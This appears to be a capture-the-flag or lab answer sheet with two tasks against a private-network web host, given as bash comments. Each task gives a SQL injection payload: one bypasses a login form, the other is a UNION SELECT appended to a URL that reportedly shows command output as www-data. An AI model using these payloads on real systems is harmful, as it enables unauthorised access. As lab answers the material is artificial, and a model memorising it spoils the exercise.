## h 10.1 p
```bash
#Open http://192.168.100.160/ in the browser
#In the login panel, enter the following SQL Injection payload:
# " or 1=1-- x
#Submit the form to bypass login (task completes automatically)
```

## h 10.2 p
```bash
#Open http://192.168.100.160/ in the browser
#Append the following SQL Injection payload to the URL (one more 'id' column than 10.2 p):
# ?id=123 union select 'id','id','id','id'-- x
#The page displays the result of the id command (www-data)
#Submit/verify the task on the platform
```
